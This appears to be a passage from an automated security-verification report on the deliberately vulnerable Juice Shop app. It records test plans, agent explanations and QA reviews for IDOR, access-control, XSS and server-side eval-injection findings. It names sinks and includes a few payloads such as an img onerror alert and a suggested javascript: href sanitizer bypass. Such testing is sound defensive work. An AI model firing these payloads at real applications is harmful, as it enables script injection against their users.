Derived request: POST /api/Users, resolved from the source for the write the agent sends or names. Reason: server.ts:438 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). The masked e-mails of account-1 (jim@juice-sh.op) and account-2 (bender@juice-sh.op) do not collide, so the collision prerequisite is unmet for these two specific pre-existing identities.
QA interpretation from review 1. Step 6 (open). Whether a newly registered account with a crafted e-mail can collide with an existing account's masked e-mail, which would directly test the core hypothesis, remains untested.
QA interpretation from review 2. Step 6 (observed). The two available fixed identities (account-1: jim@juice-sh.op, account-2: bender@juice-sh.op) do not collide under vowel-masking, so the collision cannot be demonstrated between them directly.
QA interpretation from review 2. Step 8 (open). A registration request to create a colliding e-mail via POST /api/Users was derived, but the session had no mechanism to authenticate as the newly registered account to actually invoke the data-export route as that identity, leaving the cross-identity proof unexecuted.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-119"></a>
<details>
<summary>T-119: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-121"></a>
<details>
<summary>T-121: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Hints/:id
  hypothesis: PUT /api/Hints/:id lacks an auth guard, allowing an unauthenticated caller to overwrite a hint created
    by account-1
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-124"></a>
<details>
<summary>T-124: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 8
  path: /api/BasketItems
  hypothesis: A duplicate BasketId key in POST /api/BasketItems passes the ownership check on the first value but
    stores the last value, letting account-1 insert an item into account-2's basket despite the check.
```

**Test agent's explanation** (not proof)

```text
Source confirms the access-control flaw pattern at routes/basketItems.ts:42 (checks basketIds[0], stores basketIds[last]). However, the required proof could not be completed: attempts to have account-2 create a marker-bearing basket item for ProductId 1-5 in basket 3 all failed with stock/quantity-limit errors (steps 10-12,14), and the only valid write attempt lacked the required marker (step 13, rejected for missing marker). No marker-bearing record was ever created in account-2's basket, so the cross-account duplicate-BasketId write by account-1 could not be tested, and no owner read-back with the marker exists.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Plan accepted requiring owner write with marker, attacker duplicate-BasketId write with second_marker, and owner read-back to confirm or refute cross-account basket item insertion.
QA interpretation from review 1. Step 10 (open). Attempts to create the marker-bearing basket item for account-2 across ProductIds 1-5 all failed with stock-out or quantity-limit errors; no valid marker-carrying write was achieved to serve as baseline for the duplicate-BasketId test.
QA interpretation from review 1. Step 13 (open). The one attempt with a product (5) that might have succeeded was rejected because it lacked the required marker value, so it could not be used as proof evidence.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-101"></a>
<details>
<summary>T-101: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source at server.ts:304 shows /support/logs registered with serveIndexMiddleware/serveIndex before any auth middleware, consistent with the described unauthenticated directory listing. However, every attempt to issue the actual GET request or an access-control plan_test against /support/logs (and /support/logs/) was refused by the controller as having no matching route for this finding, and derive_request was also refused since no prior recorded GET to this path exists. Without a runtime request, the finding's live exposure could not be verified; only the static source evidence supports the hypothesis.
```

**Other observations** (not verified)

```text
server.ts:304 registers app.use('/support/logs', serveIndexMiddleware, serveIndex(...)) prior to verify.accessControlChallenges(), matching the described vulnerability pattern, but no runtime request to this route was permitted by the tooling in this session.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Source confirms /support/logs is registered with serveIndexMiddleware/serveIndex before any authorization middleware, matching the described unauthenticated directory-listing code path.
QA interpretation from review 1. Step 9 (open). Every attempt to issue a live GET or access-control plan against /support/logs was refused by the controller as having no matching route in this finding, so runtime reachability of the exposure could not be confirmed or refuted.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-058"></a>
<details>
<summary>T-058: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). plan_test for a DELETE change was rejected by schema (VER-014 restricts intrusive http_request/plan_test writes to POST/PUT/PATCH), confirming the tooling has no route to execute the destructive DELETE that this IDOR finding's only endpoint requires.
QA interpretation from review 1. Step 1 (observed). Source search confirms server.ts:512 registers DELETE /rest/passkey/credentials/:id behind isAuthorized() only, with no visible ownership check in the route registration, matching the finding's claim at the routing layer.
```

</details>

<a id="details-t-113"></a>
<details>
<summary>T-113: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). plan_test for DELETE /api/Feedbacks/:id was rejected by schema validation (VER-014: DELETE not a supported method for the Verifier's proof mechanisms), confirming no permitted route exists to exercise this finding's only named request.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
DOM XSS confirmed: payload in q query param executed in browser via innerHTML sink without sanitization, alert fired with marker value.
```

**Other observations** (not verified)

```text
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-http-1.png`, `evidence/T-032-dom-xss-from-search-query-rendered-as-trusted-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-029"></a>
<details>
<summary>T-029: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: the browser did not complete an unblocked execution attempt. Agent's claim: The POST /api/Feedbacks write (step 7) submitted the payload comment containing the required marker-calling script, but the server's own response (steps 7 and 9) shows the stored/returned comment field was empty string, not the submitted HTML - indicating server-side sanitization/stripping of the comment field before storage, contrary to the finding's premise that only client-side trust is at play. The subsequent browser_check of /#/about (step 8) did not show the payload executing, and no execution context or dialog firing the marker was recorded. Because the server discarded the HTML payload rather than storing it, the client's bypassSecurityTrustHtml sink was never reached with attacker content, so the stored-XSS chain described by the finding could not be completed with this test.
```

**Other observations** (not verified)

```text
POST /api/Feedbacks accepted the request (201) but returned comment:"" instead of the submitted HTML, implying server-side filtering removes HTML/script content before storage.
browser_check on /#/about after the write showed no executed marker and no matching execution context.
Own test record: created with POST /api/Feedbacks, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/about, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:90 registers this page for a component of frontend/src/app/about/about.component.ts
Derived request: POST /api/Feedbacks, resolved from the source for the write the agent sends or names. Reason: server.ts:432 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). POST /api/Feedbacks with an HTML/script payload in comment returned a stored record with comment field empty, indicating server-side stripping before storage rather than confirming only client-side trust as the finding alleged.
QA interpretation from review 1. Step 8 (open). browser_check of /#/about did not complete execution verification (requests blocked/timed out), so no marker execution was observed to confirm the sink was reached with attacker content.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-030"></a>
<details>
<summary>T-030: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: Source confirms the sink: administration.component.ts line 74 uses sanitizer.bypassSecurityTrustHtml on raw user.email interpolated into a span, then binds via innerHTML - this is a genuine unsanitized-at-sink pattern. A stored payload was successfully created via POST /api/Users (step 3) with email containing an onerror handler constructing the required marker expression. However, three browser_check attempts against /#/administration as admin-1 (steps 4, 5, 7) all failed to complete: the headless browser's socket.io polling requests were blocked/timed out repeatedly, preventing the Angular app from fully initializing and rendering the admin table, so no execution_contexts were ever observed and the payload's execution could not be confirmed or denied. This is an environment/tooling limitation (websocket polling blocked in read-only browser mode) rather than evidence about the target's actual vulnerability status. The controller's repetition budget (two identical browser_check attempts) has been exceeded, and no further distinct diagnostic is available within the remaining budget to resolve this. Earlier proof attempt was not accepted: the browser did not complete an unblocked execution attempt
```

**Other observations** (not verified)

```text
Source at administration.component.ts:74 shows user.email wrapped in a span and passed to DomSanitizer.bypassSecurityTrustHtml without encoding, consistent with the finding's described sink.
POST /api/Users (step 3) stored an email containing an img onerror payload constructing the required marker alert.
All three browser_check attempts (steps 4,5,7) on /#/administration as admin-1 reported blocked socket.io polling and timed out before any execution_contexts were captured, so execution could not be observed either way.
Own test record: created with POST /api/Users, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/administration, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:80 registers this page for a component of frontend/src/app/administration/administration.component.ts
Derived request: POST /api/Users, resolved from the source for the write the agent sends or names. Reason: server.ts:438 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Stored payload with onerror marker successfully created via POST /api/Users, confirming the attacker-controlled email reaches storage.
QA interpretation from review 1. Step 6 (observed). Source read confirms sink: administration.component.ts wraps user.email in a span and calls sanitizer.bypassSecurityTrustHtml, bound via innerHTML, matching the finding's described mechanism.
QA interpretation from review 1. Step 7 (open). Three browser_check attempts against /#/administration as admin-1 all failed to render due to blocked/timed-out socket.io polling in read-only mode, so no execution_contexts were observed and execution of the marker could not be confirmed or denied.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-031"></a>
<details>
<summary>T-031: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: The product description sink at search-result.component.ts:113 uses bypassSecurityTrustHtml without sanitization, and a product with an injected payload was successfully stored via POST /api/Products (step 6, id 58). However, three browser_check attempts against the search page (steps 7, 8, 11) and the hacking-instructor page (step 10) did not show the payload executing — execution_contexts remained empty and no dialog fired, likely because the stored product was not surfaced on the rendered search results page within the check window or search query did not match the stored record as expected. Per the proof rules, confirmed requires an observed browser execution of the marker; that was not obtained despite a valid stored payload and correct sink identification.
```

**Other observations** (not verified)

```text
POST /api/Products succeeded (201) storing an unsanitized <img onerror=alert(...)> payload in the description field, matching the finding's vulnerable sink.
Three browser_check attempts (search page and hacking-instructor page) did not report execution of the marker expression, despite the stored record existing.
Socket.io and continue-code requests were blocked/timed out during browser_check, suggesting the check environment had unrelated network issues that may have affected full page rendering within the check window.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Derived request: GET /#/search, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:179 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: GET /#/hacking-instructor, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:183 registers this page for a component of frontend/src/app/search-result/search-result.component.ts
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). A product with an injected onerror payload in its description was successfully stored via POST /api/Products (id 58), confirming write access to the sink's data source.
QA interpretation from review 1. Step 9 (observed). Source read confirms tableData[i].description is passed through bypassSecurityTrustHtml with no sanitization, matching the claimed sink.
QA interpretation from review 1. Step 11 (open). Three browser_check attempts on the search page and one on hacking-instructor did not show execution_contexts or dialogs firing; whether the stored product was actually rendered in the DOM during the check window remains unverified, so execution could not be confirmed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-004"></a>
<details>
<summary>T-004: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: the browser did not complete an unblocked execution attempt. Agent's claim: The finding describes a client-side sanitizer bypass (bypassSecurityTrustHtml) rendering an unsanitized feedback comment via innerHTML. However, testing POST /api/Feedbacks/ with an <img onerror> payload showed the server-side sanitizeHtml (sanitize-html library, confirmed in lib/insecurity.ts and models/feedback.ts) strips the payload before storage: the stored and subsequently retrieved comment was empty (steps 5-6). Since the server never persists or returns the injected markup, the vulnerable client-side sink in about.component.ts is never reached with attacker HTML through this write route, so no browser execution could be attempted or proven for this variant.
```

**Other observations** (not verified)

```text
Server-side sanitizeHtml (sanitize-html default config) strips <img onerror=...> payloads before storage, confirmed via POST then GET returning empty comment.
The client-side bypassSecurityTrustHtml sink in about.component.ts remains unsanitized in principle, but this variant's write path (POST /api/Feedbacks) does not let attacker markup survive to reach it.
Budget exhausted (1 remaining decision) before an alternate payload shape (e.g. allowed-tag based vectors) could be tested per QA feedback.
Prerequisite read: GET /rest/captcha, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/Feedbacks/10, a request this finding's test needed but the assessment does not name (VER-047).
Runtime prerequisite Server stripped payload from comment at write time, leaving it empty: observed (recorded steps [5, 6]).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). POST /api/Feedbacks/ with an onerror-based img payload was accepted (201) but the stored comment field was returned as an empty string, indicating server-side stripping of this specific payload before persistence.
QA interpretation from review 1. Step 7 (observed). Source confirms models/feedback.ts calls security.sanitizeHtml(comment) using the sanitize-html library before storage, consistent with the empty stored comment observed.
QA interpretation from review 1. Step 6 (open). Only the onerror-attribute payload was tested against the sanitizer; whether other payload shapes (e.g. allowed tags/attributes under sanitize-html defaults) survive sanitization and reach the about-page innerHTML sink remains untested.
QA interpretation from review 2. Step 5 (observed). POST /api/Feedbacks with an <img src=x onerror=...> payload was accepted (201) but the stored comment field was returned empty, indicating server-side stripping of that payload shape.
QA interpretation from review 2. Step 6 (observed). GET /api/Feedbacks/10 confirms the persisted comment is empty, so that specific payload does not reach the about page's innerHTML sink via this route.
QA interpretation from review 2. Step 7 (open). Source shows sanitize-html is applied server-side (models/feedback.ts, lib/insecurity.ts) but only one payload shape was tested against it; whether sanitize-html's default allow-list permits an alternate vector (e.g. javascript: URI in an allowed tag) that survives and reaches the sink remains untested.

The test confirmed only that one payload shape (<img onerror>) is stripped by server-side sanitizeHtml before storage, leaving comment empty. sanitize-html's default config permits certain tags/attributes (e.g. <a href>), and does not reliably block javascript: URIs or allowed-attribute vectors on its own; the conclusion that the client sink at about.component.ts:120 is categorically unreachable via the feedback write route rests on a single negative test.
Follow-up question: Does a payload using sanitize-html's default-allowed tags/attributes (e.g. an anchor with a javascript: href, or an allowed tag with an event-bearing attribute not covered by the default filter) survive POST /api/Feedbacks and come back unescaped from GET /api/Feedbacks/:id or the about page's find() call?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-076"></a>
<details>
<summary>T-076: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: no indirect proof exists for this class; only code evaluation has one, the name test (VER-066). Agent's claim: Source review (steps 1,7) confirms trackOrder echoes the id parameter unsanitized into orderId when the reflectedXssChallenge flag is enabled, and step 8 confirmed the API reflects raw HTML (<img src=x onerror=alert(1)>) unescaped in the JSON response. The frontend component (step 1, line 49) then wraps results.data[0].orderId in sanitizer.bypassSecurityTrustHtml, which disables Angular's sanitizer, matching the CWE-79 mechanism described. However, two browser_check attempts (steps 9 and 10) with the marker payload in the id query parameter did not show the alert executing — the headless browser reported no execution_contexts and no dialogs, with several background requests timing out. Without an observed execution of the marker in the proof browser, the XSS cannot be confirmed per the proof rules for this finding class, even though server-side reflection and the sink's use of bypassSecurityTrustHtml strongly suggest the vulnerability is real.
```

**Other observations** (not verified)

```text
server reflects raw, unsanitized HTML for crafted order IDs (step 8)
sink uses DomSanitizer.bypassSecurityTrustHtml on the reflected value (step 1, line 49)
browser_check did not observe payload execution in two attempts (steps 9, 10), likely due to environment/network timeouts blocking page load rather than a disproof of the sink behavior
Prerequisite read: GET /rest/track-order/%3Cimg%20src=x%20onerror=alert(1)%3E, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: GET /#/track-result, resolved from the source before the test. Reason: frontend/src/app/app.routing.ts:191 registers this page for a component of frontend/src/app/track-result/track-result.component.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 7 (observed). Source confirms trackOrder echoes the id parameter into orderId with only truncation (no escaping) when reflectedXssChallenge is enabled.
QA interpretation from review 1. Step 8 (observed). Live HTTP request shows the server reflects the raw <img onerror> payload unescaped in the JSON response, confirming the reflectedXssChallenge path is active at runtime.
QA interpretation from review 1. Step 9 (open). Browser_check against the live route did not observe script execution; execution_contexts and dialogs were empty, with background requests timing out rather than the payload being rejected or sanitized.
QA interpretation from review 1. Step 10 (open). A retry with extended wait_ms likewise produced no execution evidence, leaving confirmation of client-side execution unresolved though reachability and server-side reflection are established.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-077"></a>
<details>
<summary>T-077: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms the vulnerable path (models/product.ts:61, restfulXssChallenge flag) and the POST /api/Products route (server.ts:399) exists, but every attempt to actually create the product with the marker payload was refused by the test controller: admin-1 is read-only and cannot write, and the subsequent account-1 write attempt was refused as the single permitted write for this finding having already been consumed/rejected (VER-008). No product record carrying the marker was ever successfully stored, so there is no page to render in browser_check and no executed alert to observe. Without a successful write, proof of stored XSS execution cannot be obtained within the remaining budget.
```

**Other observations** (not verified)

```text
models/product.ts:61 shows description.set() skips sanitization only when restfulXssChallenge is enabled, otherwise calls security.sanitizeSecure
server.ts:399 registers POST /api/Products requiring authorization
Write attempts: admin-1 refused (privileged/read-only), account-1 refused (write budget/control exhausted) - no record created
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). Source confirms models/product.ts description setter skips sanitizeSecure when restfulXssChallenge flag enabled, storing raw description.
QA interpretation from review 1. Step 6 (open). admin-1 write attempt was refused as privileged-read-only; no write occurred with that identity.
QA interpretation from review 1. Step 7 (open). account-1 write attempt was refused because the finding's single permitted write record was already consumed, so no marker was ever persisted and no browser_check of execution could be performed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-129"></a>
<details>
<summary>T-129: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The sink at data-export.component.ts:72 calls document.write(this.userData) with no sanitization, confirming the vulnerable pattern exists in source. However, proving exploitation requires injecting markup into one of the fields (username, memory caption, order, or review message/author) that dataExport.ts assembles into userData, then triggering /rest/user/data-export and observing execution in a browser_check. The review-creation route (PUT /rest/products/:id/reviews) that could stock a payload into the 'author'/'message' fields consumed by dataExport is not a route declared for this finding, and both a direct http_request and a derive_request citing the route's declaration (routes/createProductReviews.ts) were refused by the controller as out of scope for this finding. Without an evidenced, in-scope write route to seed attacker-controlled data into userData, and without being able to call /rest/user/data-export itself as a write (it is a POST not named in the finding), the chain cannot be completed within the permitted test surface. No execution was observed because no payload could be stored and retrieved through this finding's declared/evidenced routes.
```

**Other observations** (not verified)

```text
Sink confirmed at frontend/src/app/data-export/data-export.component.ts:72: window.open(...).document.write(this.userData) with no encoding.
Server route /rest/user/data-export (POST) assembles userData from username, email, memories, orders, reviews (routes/dataExport.ts).
Attempts to use PUT /rest/products/:id/reviews to seed a stored payload into reviews (author/message) were refused as not in scope for this finding; derive_request citing the same source file was also refused.
No in-scope write route was available to inject attacker-controlled markup into userData, so the exploit chain could not be exercised end-to-end.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Confirms the sink: window.open().document.write(this.userData) with no sanitization at data-export.component.ts:72.
QA interpretation from review 1. Step 3 (observed). Confirms dataExport route builds userData from username, email, memories, orders and reviews (author/message) without server-side encoding visible in the read segment.
QA interpretation from review 1. Step 6 (open). Attempt to seed a markup payload via PUT /rest/products/:id/reviews was refused as out of scope for this finding, leaving the attacker-controlled-field path to userData unexercised.
QA interpretation from review 1. Step 9 (open). Retry of the review-write attempt was likewise refused; no in-scope route could inject data into userData, so execution of the document.write sink was never observed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-075"></a>
<details>
<summary>T-075: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (observed). saveLoginIp.ts reads 'true-client-ip' header, applies security.sanitizeSecure to it unless the httpHeaderXssChallenge toggle is active, establishing that attacker control of lastLoginIp requires either disabled sanitization or a sanitizer bypass, not a direct unsanitized path.
QA interpretation from review 1. Step 4 (open). sanitizeSecure recursively applies sanitizeHtml (sanitize-html library) until stable; whether this library's default config permits any script-executing markup was not tested, leaving open whether a bypass payload could still reach the lastLoginIp claim.
QA interpretation from review 2. Step 2 (observed). saveLoginIp reads the 'true-client-ip' request header and, unless the httpHeaderXssChallenge toggle is enabled, sanitizes it via sanitizeSecure before storing as lastLoginIp; this establishes the header as the attacker-influenced input path into the JWT claim.
QA interpretation from review 2. Step 2 (open). When httpHeaderXssChallenge is enabled, the sanitizeSecure call is skipped (only an exact-match solveIf check runs), so whether the running instance has this flag enabled is unresolved and directly determines exploitability; no check_prerequisite was run to confirm this.
QA interpretation from review 2. Step 5 (open). No http_request or browser_check was performed against the live /rest/saveLoginIp route or the last-login-ip page to observe actual runtime sanitization behavior or script execution; conclusions rest solely on static source reading.

Source review shows saveLoginIp only calls sanitizeSecure on the header-derived lastLoginIp inside the else branch, i.e. when the httpHeaderXssChallenge flag is NOT enabled. When that challenge is enabled, the code instead only checks for an exact match via solveIf and skips sanitization entirely, meaning an attacker-controlled 'true-client-ip' header would reach the stored lastLoginIp unsanitized. No step checked whether this challenge flag is active in the running configuration, which is the key runtime prerequisite for exploitability.
Follow-up question: Was check_prerequisite used to determine whether challenges.httpHeaderXssChallenge is enabled in the running instance, since that toggle determines whether sanitizeSecure is applied at all to the forwarded header value?

No http_request was ever issued to GET /rest/saveLoginIp with a 'true-client-ip' header to observe actual server behavior (sanitized vs raw stored value), and no browser_check loaded the last-login-ip page afterward to see whether a marker payload executed. All five recorded steps are source reads/searches only.
Follow-up question: Can an http_request be sent to /rest/saveLoginIp with a header value such as a benign marker string, followed by a browser_check of the last-login-ip page, to observe whether the stored value is sanitized or executes as injected markup?
```

</details>

<a id="details-t-130"></a>
<details>
<summary>T-130: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). Source search confirms score-board.component.ts:103 calls bypassSecurityTrustHtml on challenge.description, matching the finding's code location.
QA interpretation from review 1. Step 2 (open). Search for Challenges routes found POST /api/Challenges denied to all users; no evidence yet of any route or identity that can write/modify challenge.description, leaving the write-path prerequisite unresolved.
QA interpretation from review 2. Step 4 (open). restify(Challenge) search returned no matches, inconclusive as to how challenge records are normally mutated.
QA interpretation from review 2. Step 6 (observed). /api/Challenges/:id and /api/Challenges POST routes are protected by security.denyAll(), indicating no direct API write path to challenge.description via this route.

Steps 4-6 only confirmed that /api/Challenges write routes are blocked (security.denyAll()), but no check_prerequisite was run to determine whether any other path (seed data, continueCode restore, admin endpoints) can alter challenge.description at runtime. The conclusion that there is no write path remains a source-reading inference, not a tested prerequisite result.
Follow-up question: Can you run check_prerequisite against the score-board route to formally establish whether any reachable write path to challenge.description exists in the running configuration, and record that as the basis for an inconclusive/not-affected verdict?

No browser_check was ever executed against GET /#/score-board. The proof contract requires observing execution of a generated marker on the evidenced route; this has not been attempted at all, even to establish a negative/inconclusive result after confirming no write path exists.
Follow-up question: Given the write-path findings, will a browser_check still be run to directly confirm that unsanitized challenge descriptions cannot be injected, or is the test agent treating this as inconclusive solely on the basis of blocked write routes?

Only three search_source queries targeting /api/Challenges write routes were run; other potential description-mutation paths (e.g. custom-challenge config files, i18n overrides, NFT/web3 challenge metadata, admin challenge edit UI) were not explored before concluding no attacker write path exists.
Follow-up question: Were other configuration or admin-accessible paths that could set or override challenge.description (e.g. custom config YAML, admin UI panels) checked, or is the absence of a write path based solely on the /api/Challenges route being denied?
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /profile
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 41
  path: /profile
  hypothesis: 'Username field is eval''d server-side when matching #{...}; setting username to vrfcf79fa1b#{expr}
    should execute arithmetic and reflect the computed result in the profile page, with the marker preserved outside
    the evaluated expression.'
```

**Test agent's explanation** (not proof)

```text
The username field is evaluated server-side via eval() when matching #{...}, confirmed by boolean injection controls: true-arithmetic expressions produced responses of consistent length (5132) matching each other across repeats, false-arithmetic expressions produced a different consistent length (5129), stably split across two repeated pairs, proving the expression inside #{} is executed by the backend and its result reflected in the profile page.
```

**Other observations** (not verified)

```text
Server-side syntax-breaking control-character probe did not trigger a distinguishable engine error, so proof relied on the evaluated-arithmetic boolean experiment instead.
Derived request: GET /profile, resolved from the source before the test. Reason: server.ts:704 registers it for a handler of routes/userProfile.ts
Derived request: POST /profile, resolved from the source for the plan that names it. Reason: server.ts:705 declares it; derived by the Verifier for the plan that names it (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
